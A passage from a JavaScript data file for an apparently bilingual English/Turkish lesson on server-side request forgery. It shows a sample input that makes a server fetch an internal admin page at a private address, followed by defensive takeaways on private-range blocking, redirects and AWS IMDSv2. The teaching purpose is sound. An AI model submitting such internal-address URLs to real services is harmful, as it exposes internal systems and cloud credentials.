              { title: T('URL = http://10.0.3.17:8080/admin', 'URL = http://10.0.3.17:8080/admin'), broken: crash(T('Server fetches the internal admin page', 'Sunucu iç admin sayfasını çekiyor')), fixed: good(T('The browser can\'t reach it; nothing leaks', 'Tarayıcı ona ulaşamıyor; hiçbir şey sızmıyor')) },
            ],
          },
        },
        takeaways: [
          { title: T('Your server is inside the wall', 'Sunucun duvarın içinde'), text: T('Firewalls block traffic coming in, not requests your own server makes. Any feature that fetches a user\'s URL can reach your internal network.', 'Firewall\'lar içeri gelen trafiği engeller, kendi sunucunun attığı istekleri değil. Kullanıcının URL\'sini çeken her özellik iç ağına ulaşabilir.') },
          { title: T('Check the IP you actually connect to', 'Gerçekten bağlandığın IP\'yi kontrol et'), text: T('Validate the scheme, block private ranges at connect time, don\'t follow redirects, and add a timeout and size limit.', 'Şemayı doğrula, özel adres aralıklarını bağlantı anında engelle, yönlendirmeleri takip etme, zaman aşımı ve boyut sınırı ekle.') },
          { title: T('IMDSv2 on AWS', 'AWS\'de IMDSv2'), text: T('Requiring IMDSv2 turns the most damaging SSRF target, the instance credentials, into something a simple GET can\'t read.', 'IMDSv2\'yi zorunlu kılmak, en zararlı SSRF hedefini, sunucunun kimlik bilgilerini, basit bir GET\'in okuyamayacağı bir şeye dönüştürür.') },
        ],
      },
    ],
  });
})();
